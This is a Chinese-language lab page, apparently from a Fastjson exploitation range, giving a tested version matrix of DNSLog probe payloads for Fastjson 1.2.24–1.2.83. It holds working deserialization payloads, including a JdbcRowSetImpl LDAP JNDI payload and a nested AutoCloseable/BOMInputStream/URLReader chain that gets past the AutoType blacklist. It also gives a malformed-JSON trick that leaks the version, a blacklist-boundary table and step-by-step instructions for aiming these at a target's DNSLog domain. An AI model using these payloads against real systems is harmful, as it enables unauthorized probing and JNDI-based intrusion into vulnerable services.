---
id: dnslog-version-matrix
title: DNSLog 探测 Payload 版本矩阵（实测）
category: FastJSON 版本检测
navLabel: Dnslog 版本矩阵
navOrder: 4
learnOrder: 5
difficulty: 进阶
affected: all
scenario: dnslog-version-matrix
businessEndpoint: /api/parse
businessField: prefs
summary: DNSLog 探测 payload 随 Fastjson 版本变化——AutoType 黑白名单逐版收紧，1.2.47 起 URL/InetAddress/JdbcRowSetImpl 被封，1.2.68 起 InetAddress 也被封，1.2.83 连 commons-io 全系都封。必须按版本选 gadget。附实测矩阵与本地监听验证方法。
source: v2
versions: all
---

# DNSLog 探测 Payload 版本矩阵（实测）

## 结论先说

**会变，而且变化很大。** 同一个 DNSLog payload 在不同版本上的结果从「触发回连」到「被黑名单拦」不等，原因是 Fastjson 的 AutoType 黑白名单逐版收紧：

| 版本 | 关键变化 | DNSLog 探测可用性 |
|---|---|---|
| 1.2.24 | AutoType 默认全开，无黑名单 | 几乎任意 gadget 可用 |
| 1.2.47 | 引入黑名单，`java.net.URL`、`InetAddress`、`JdbcRowSetImpl`、commons-io 全系被封 | 需绕黑名单（`BOMInputStream` 链） |
| 1.2.68 | 黑名单扩充，`java.net.InetAddress` 也被封 | 同上 |
| 1.2.80 | 继续扩充，`java.io.FileOutputStream` 被封 | 同上 |
| 1.2.83 | commons-io 全系被封 | 纯解析下**无**可用 DNS 链 |

## 一、实测矩阵：payload × 版本

测试条件：JDK8，commons-io 2.6，mysql 5.1.47，`/api/parse`（`autoTypeEnabled=true`）。
判据：`DNS-TRIGGERED` = 本地 HTTP 监听收到真实请求，或异常消息含探针主机名。

| payload | 1.2.24 | 1.2.47 | 1.2.68 | 1.2.80 | 1.2.83 |
|---|---|---|---|---|---|
| `java.net.URL`（单独） | PARSED ⚠️ | BLOCK | BLOCK | BLOCK | BLOCK |
| `java.net.InetAddress` | OTHER | OTHER | BLOCK | BLOCK | BLOCK |
| `com.sun.rowset.JdbcRowSetImpl`（LDAP） | **DNS ✅** | BLOCK | BLOCK | BLOCK | BLOCK |
| `jdk.nashorn.api.scripting.URLReader` | NO-CTOR | BLOCK | BLOCK | BLOCK | BLOCK |
| **`BOMInputStream` + `URLReader`** | NO-CTOR | **DNS ✅** | **DNS ✅** | **DNS ✅** | BLOCK |
| `AutoCloseable` + `URLReader` | NO-CTOR | PARSED | PARSED | PARSED | PARSED |
| `ReaderInputStream` + `URLReader` | PARSED | PARSED | PARSED | PARSED | BLOCK |

> **关键区别 1**：`PARSED` 只代表对象构造成功，**没有发起网络请求**。
> `java.net.URL` 在 1.2.24 能解析成功，但 `val` 走的是字符串构造，不会 `openConnection()`。
> 必须让构造/setter 过程真正读取数据（`BOMInputStream` 构造读流、`JdbcRowSetImpl.autoCommit` 触发 lookup），才会产生 DNS。
>
> **关键区别 2**：`BOMInputStream` 在 1.2.24 报 `NO-CTOR`（无默认构造，fastjson 无法实例化），
> 所以 1.2.24 要用 `JdbcRowSetImpl`；1.2.47~1.2.80 反过来——`JdbcRowSetImpl` 被黑名单，`BOMInputStream` 嵌套可用。

## 二、本地监听验证法（推荐）

不要只靠 DNSLog 平台「有没有记录」判断——延迟和缓存会造成误判。用本地监听拿到确凿证据：

```python
import http.server, socketserver, threading
hits = []
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        hits.append(self.path)
        self.send_response(200); self.send_header('Content-Length','2'); self.end_headers()
        self.wfile.write(b'ok')
    def log_message(self, *a): pass
socketserver.TCPServer.allow_reuse_address = True
srv = socketserver.TCPServer(("127.0.0.1", 9911), H)
threading.Thread(target=srv.serve_forever, daemon=True).start()
```

payload 里把域名换成 `http://127.0.0.1:9911/<版本标记>`，发包后看 `hits` 是否出现该路径。

实测结果（各版本用同一 payload 模板，仅改路径标记）：

| 版本 | 监听命中 | 路径 |
|---|---|---|
| 1.2.24 | ❌ | —（`BOMInputStream` 无默认构造） |
| 1.2.47 | ✅ | `/dns-proof-v1247` |
| 1.2.68 | ✅ | `/dns-proof-v1268` |
| 1.2.80 | ✅ | `/dns-proof-v1280` |
| 1.2.83 | ❌ | —（`BOMInputStream` 被黑名单） |

## 三、按版本选 payload

### 3.1 1.2.24（无黑名单）

```
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://YOUR-DNSLOG-DOMAIN/x","autoCommit":true}
```

实测：本地 LDAP 监听（3917 端口）收到连接。

> **不要用 `java.net.URL`**：1.2.24 下它返回 `parsedType=java.net.URL` 但**不发起连接**，
> 因为 `val` 走的是字符串构造，不会调用 `openConnection()`。实测本地 HTTP 监听收不到请求。

### 3.2 1.2.47 / 1.2.68 / 1.2.80（绕黑名单）

`java.net.URL` 已被封，用 commons-io 的 `BOMInputStream` 构造函数读取 URL：

```json
{
  "x": {
    "@type": "java.lang.AutoCloseable",
    "@type": "org.apache.commons.io.input.BOMInputStream",
    "delegate": {
      "@type": "org.apache.commons.io.input.ReaderInputStream",
      "reader": {
        "@type": "jdk.nashorn.api.scripting.URLReader",
        "url": "http://YOUR-DNSLOG-DOMAIN/"
      },
      "charsetName": "UTF-8",
      "bufferSize": 1024
    },
    "boms": [
      {
        "@type": "org.apache.commons.io.ByteOrderMark",
        "charsetName": "UTF-8",
        "bytes": [70]
      }
    ]
  }
}
```

实测：三版本均在本机 9911 端口收到请求，路径分别带 `v1247`/`v1268`/`v1280` 标记。

> 这是**跨 1.2.47~1.2.80 通用**的 DNSLog 探测 payload。

### 3.3 1.2.83

`BOMInputStream`、`ReaderInputStream`、`TeeInputStream`、`WriterOutputStream` 全部被黑名单。实测以下 payload **均无法触发 DNS**：

- `java.net.URL` / `InetAddress` / `Inet4Address`
- `JdbcRowSetImpl`（LDAP）
- `URLReader`（直接 / 经 AutoCloseable / 经 Throwable）
- `HikariConfig` + `jdbcUrl`
- `JndiObjectFactoryBean`
- `BasicDataSource`
- commons-io 全系

**1.2.83 纯解析下没有可用的 DNSLog 触发链。** 该版本的探测应改用「异常回显」法（见下节）。

## 四、更可靠的替代：异常回显版本探测（全版本通用）

不依赖 DNS，利用畸形 JSON 让 fastjson 在异常消息里吐出自身版本号：

```
{"@type":"java.lang.AutoCloseable"
```

（故意缺最后一个 `}`）

实测各版本 `/api/parse` 的异常消息：

| 版本 | 异常里泄露的版本号 |
|---|---|
| 1.2.24 | 无（报语法错误但不带版本） |
| 1.2.47 | `1.2.47` |
| 1.2.68 | `1.2.68` |
| 1.2.80 | **`1.2.76`**（上游常量错误，实际是 1.2.80） |
| 1.2.83 | `1.2.83` |

> 1.2.80 的 `JSON.VERSION` 常量写的是 `1.2.76`，这是 fastjson 上游已知问题。
> 看到 `1.2.76` 时应判定为 1.2.80（1.2.76 未单独发布）。

## 五、黑名单边界实测

`{"@type":"<类名>"}` 探测各版本是否放行：

| 类 | 1.2.24 | 1.2.47 | 1.2.68 | 1.2.80 | 1.2.83 |
|---|---|---|---|---|---|
| `java.net.URL` | OK | BLOCK | BLOCK | BLOCK | BLOCK |
| `java.net.InetAddress` | OK | OK | BLOCK | BLOCK | BLOCK |
| `java.net.Inet4Address` | OK | OK | OK | OK | OK |
| `com.sun.rowset.JdbcRowSetImpl` | OK | BLOCK | BLOCK | BLOCK | BLOCK |
| `jdk.nashorn.api.scripting.URLReader` | OK | BLOCK | BLOCK | BLOCK | BLOCK |
| `org.apache.commons.io.input.BOMInputStream` | OK | BLOCK | BLOCK | BLOCK | BLOCK |
| `org.apache.commons.io.input.ReaderInputStream` | OK | BLOCK | BLOCK | BLOCK | BLOCK |
| `java.io.FileOutputStream` | OK | NO-CTOR | NO-CTOR | BLOCK | BLOCK |
| `com.zaxxer.hikari.HikariConfig` | OK | OK | BLOCK | BLOCK | BLOCK |
| `org.springframework.jndi.JndiObjectFactoryBean` | OK | BLOCK | BLOCK | BLOCK | BLOCK |

> 注意：`BOMInputStream` 在 1.2.47 起就标 BLOCK，但**嵌套在 `AutoCloseable` 里仍可用**——
> 黑名单只拦顶层 `@type`，不拦嵌套字段。这是 3.2 节能跨三版本生效的原因。

## 六、复现步骤

1. 确认目标版本（优先用第四节异常回显法）；
2. 按版本从第三节取对应 payload；
3. 把 `YOUR-DNSLOG-DOMAIN` 换成你的 DNSLog 根域名；
4. 先按第二节起本地监听验证链是否真能触发，再上真实 DNSLog；
5. 无回连时先查黑名单边界（第五节），确认该类在目标版本是否放行。

## 来源

- 实测环境：fastjson-range-v2 2.0.16，JDK 1.8.0_191，`/api/parse`
- 版本矩阵：1.2.24 / 1.2.47 / 1.2.68 / 1.2.80 / 1.2.83
- 关联条目：`detect-dnslog`、`detect-autoCloseable`
